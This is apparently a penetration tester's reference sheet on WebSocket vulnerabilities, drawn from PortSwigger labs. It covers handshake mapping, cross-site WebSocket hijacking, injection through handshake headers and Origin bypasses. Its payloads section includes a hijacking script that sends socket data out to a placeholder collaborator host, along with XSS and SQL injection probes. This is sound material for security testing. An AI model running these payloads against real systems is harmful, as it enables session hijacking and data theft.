# WebSockets

## Sources
- Topic overview: https://portswigger.net/web-security/websockets/what-are-websockets
- Cross-site WebSocket hijacking: https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking
- Manipulating WebSocket messages with Burp Suite: https://portswigger.net/burp/documentation/desktop/testing-workflow/vulnerabilities/websockets/manipulating-websocket-messages
- Read 2026-11-14. Lab count verified: 3 labs (1 Apprentice, 2 Practitioner).

## When and where to test
- Features built on persistent two-way channels: live chat/support, notifications, live feeds/prices, collaborative editing, multiplayer state, Socket.io-style endpoints.
- Test whenever you see an HTTP upgrade handshake (`Upgrade: websocket`, `Sec-WebSocket-Key`) in proxy history, or `ws://` / `wss://` URLs in JS.
- The handshake is a normal HTTP GET first: every HTTP-layer test (auth, headers, origin) applies to it. The message channel is a second surface: every injection test applies to message contents.

## Detection probes
1. Map the handshake: record method, path, Origin, Cookie, any token parameter/header, and the 101 response. Note whether auth relies on cookies alone.
2. Replay the handshake with a spoofed `Origin` (arbitrary domain, then `null`): a 101 with no origin check is the CSWSH precondition.
3. Inspect live messages: send normal traffic, watch message shapes (JSON? plain? prefixed?). Look for reflected fields, IDs, and server-pushed data.
4. Modify one message field at a time (intercept/resend): inert markers first (`HTMARKER123`), then classic probes (`'`, `<ht>`, `{{7*7}}`) to see which lane (SQLi/XSS/SSTI) the message handler feeds.
5. Test handshake-header reflection: add/alter headers on the handshake (`X-Forwarded-For`, custom headers) and watch whether values appear in subsequent socket messages.

## Test cases
1. **Manipulating WebSocket messages to exploit vulnerabilities (Apprentice).** Intercept messages in the proxy WebSocket history, resend modified versions (e.g. via Repeater), and deliver a standard injection through a message field. Technique: treat messages exactly like request parameters; the transport is new, the vulns are the same.
2. **Cross-site WebSocket hijacking (Practitioner).** Preconditions: handshake auth is cookie-only (no CSRF token or unpredictable value), and the server does not validate `Origin`. From a cross-origin page, open the socket with the victim's cookies, send the application's normal messages (e.g. a `READY`/history trigger), and read responses back. Proves session-riding over WebSockets. Note: `Sec-WebSocket-Key` is a random anti-cache value, not an auth token — its presence does not protect the handshake.
3. **Manipulating the WebSocket handshake to exploit vulnerabilities (Practitioner).** Inject through handshake headers: values supplied at handshake time (e.g. forwarded-for headers) can be stored and reflected into later socket messages, enabling XSS or other injection through the handshake rather than through a message. Technique: vary handshake headers, then observe message content for reflection.

## Bypass library
- **Missing Origin validation:** any cross-origin page can open the socket. Test `Origin: https://evil.example`, `Origin: null`, and absent Origin.
- **SameSite interplay:** `SameSite=Strict/Lax` cookies may block cross-site handshakes; the bypass chain is a same-site foothold (sibling subdomain XSS, client-side redirect) that makes the handshake same-site. See csrf.md SameSite bypasses.
- **Token placement gaps:** a token in the handshake URL query may be logged/leaked; a token checked only on some message types leaves others open. Test each message type separately.
- **Handshake-header trust:** forwarded headers accepted without validation become injection points when reflected into messages.

## Payloads
- Handshake probe: `GET /chat HTTP/1.1`, `Host: target`, `Upgrade: websocket`, `Connection: Upgrade`, `Sec-WebSocket-Version: 13`, `Sec-WebSocket-Key: <base64>`, `Origin: https://evil.example`, `Cookie: session=<own>`.
- Origin variants: `https://evil.example`, `null`, (header removed), `https://target.evil.example`, `https://evil-target.com`.
- CSWSH proof sketch (lab/own-origin only): `var ws = new WebSocket('wss://target/chat'); ws.onopen = () => ws.send('READY'); ws.onmessage = e => fetch('https://<own-collaborator>/?d=' + encodeURIComponent(e.data));`
- Message probes: `HTMARKER123`, `' OR '1'='1`, `<img src=x onerror=alert(1)>`, `{{7*7}}`, `{"role":"admin"}` (field tampering per message schema).

## Impact notes
- CSWSH: perform actions and read data as the victim over their authenticated socket (chat history, account data, actions triggered by messages).
- Message injection: same impact as the underlying vuln class (stored XSS via chat, SQLi via message fields, logic abuse via tampered message fields).

## Safe-testing notes
- Own session only. Never open sockets in a real victim's browser; prove CSWSH from your own second origin against your own account, with program authorization.
- Do not exfiltrate other users' data. Keep message fuzzing rate-limited; flooding a socket can disrupt the service.

## Coverage
- Labs enumerated: 3/3. Pages read: topic overview, CSWSH page (via search excerpts + full snippets), Burp manipulating-messages tutorial. The handshake-manipulation lab's full page was not fetched; its entry describes the technique at topic level. No content invented beyond fetched material.
